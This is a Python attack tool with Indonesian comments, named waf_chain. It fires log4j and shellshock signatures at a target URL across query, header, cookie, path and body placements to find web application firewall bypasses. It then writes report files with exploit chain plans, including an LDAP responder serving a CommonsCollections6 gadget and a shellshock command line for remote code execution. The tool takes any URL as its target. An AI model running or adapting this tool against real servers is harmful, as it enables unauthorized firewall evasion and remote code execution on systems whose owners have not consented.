"""waf_chain: WAF bypass -> rencana rantai exploit, otomatis.

Alur:
  1. klasifikasi WAF (cf-edge / origin)
  2. kirim signature yang sama di banyak penempatan (query/header/cookie/path/body)
  3. kalau ada penempatan yang DIBLOKIR dan penempatan body yang LOLOS,
     itu bypass -> susun rencana rantai (JNDI/log4j, CGI/shellshock, dsb)
  4. tulis laporan markdown + JSON

    python menvora_tools.py waf_chain https://target

Dipulihkan dari Decepticon MCP lama: nama tool `waf_*` + workflow WAF-<host>.json.
"""
from __future__ import annotations

import json
import time
import uuid
from pathlib import Path

import waf_body_bypass as B
import waf

REPORTS = Path(__file__).parent.parent / "reports"
PLACEMENTS = ("query", "header", "cookie", "path", "body-form", "body-json",
              "body-text", "body-xml", "body-chunked")
BODY = {"body-form", "body-json", "body-text", "body-xml", "body-chunked"}


def matrix(url: str, delay: float = 0.8) -> list[dict]:
    nonce = uuid.uuid4().hex[:8]
    rows = []
    for sig_name, sig in B.SIGS.items():
        for kind in PLACEMENTS:
            resp = B.fetch(f"{url.rstrip('/')}/waf-lab-{nonce}", kind, sig)
            rows.append({"sig": sig_name, "placement": kind, "status": resp["status"],
                         "state": B.state(resp), "len": resp["len"]})
            time.sleep(delay)
    return rows


def analyse(rows: list[dict]) -> dict:
    out = {}
    for sig in {r["sig"] for r in rows}:
        block = {r["placement"] for r in rows if r["sig"] == sig and r["state"] == "blocked"}
        passed = {r["placement"] for r in rows if r["sig"] == sig and r["state"] == "passed"}
        bypass = sorted(passed & BODY) if block else []
        out[sig] = {"blocked": sorted(block), "passed": sorted(passed), "bypass_body": bypass}
    return out


def plan(sig: str) -> list[str]:
    if sig == "log4j":
        return [
            "Payload JNDI dikirim di body (lolos WAF).",
            "Jalankan LDAP responder (labs/log4j-rce-origin/ldap_server.py) yang mengirim javaSerializedData.",
            "Generate gadget: java Gen \"touch /proof/RCE\" (CommonsCollections6).",
            "Origin deserialisasi -> Runtime.exec -> bukti file/DB/shell.",
            "Kalau origin memakai JDK baru, cek trustSerialData / trustURLCodebase.",
        ]
    if sig == "shellshock":
        return [
            "Payload shellshock dikirim di body (lolos WAF).",
            "Cari origin CGI/bash yang membaca body sebagai env (CGI, mod_cgi, FastCGI).",
            "Uji dengan `() { :; }; /bin/bash -c 'id > /tmp/p'`.",
        ]
    return ["Tidak ada bypass pada matrix ini."]


def run(url: str, delay: float = 0.8) -> dict:
    info = waf.classify(url)
    rows = matrix(url, delay)
    ana = analyse(rows)
    bypass = {s: v for s, v in ana.items() if v["bypass_body"]}
    REPORTS.mkdir(parents=True, exist_ok=True)
    ts = time.strftime("%Y%m%d-%H%M%S", time.gmtime())
    host = url.split("//")[-1].split("/")[0].replace(":", "-")
    report = {
        "url": url, "generated": ts, "waf": info, "matrix": rows,
        "analysis": ana, "bypass": {s: v["bypass_body"] for s, v in bypass.items()},
        "verdict": "bypass" if bypass else ("inconclusive: tidak ada penempatan yang diblokir" if not any(a["blocked"] for a in ana.values()) else "no bypass"),
    }
    (REPORTS / f"waf-chain-{host}-{ts}.json").write_text(json.dumps(report, indent=1))
    lines = [f"# WAF chain report {url}", "", f"- WAF: {info.get('class')} ({info.get('server')})",
             f"- Verdict: **{report['verdict']}**", "", "| Signature | Diblokir di | Lolos di body |", "|---|---|---|"]
    for s, v in ana.items():
        lines.append(f"| {s} | {', '.join(v['blocked']) or '-'} | {', '.join(v['bypass_body']) or '-'} |")
    for s in bypass:
        lines += ["", f"## Rencana rantai: {s}", "", *[f"{n}. {step}" for n, step in enumerate(plan(s), 1)]]
    (REPORTS / f"waf-chain-{host}-{ts}.md").write_text("\n".join(lines) + "\n")
    return report


if __name__ == "__main__":
    import sys
    if len(sys.argv) == 1:
        # self-check of the detection logic (no network)
        rows = [
            {"sig": "log4j", "placement": "header", "state": "blocked"},
            {"sig": "log4j", "placement": "body-json", "state": "passed"},
            {"sig": "shellshock", "placement": "query", "state": "passed"},
        ]
        res = analyse(rows)
        assert res["log4j"]["bypass_body"] == ["body-json"], res
        assert res["shellshock"]["bypass_body"] == [], res
        print("selftest ok")
    else:
        print(json.dumps(run(sys.argv[1]), indent=1)[:1500])
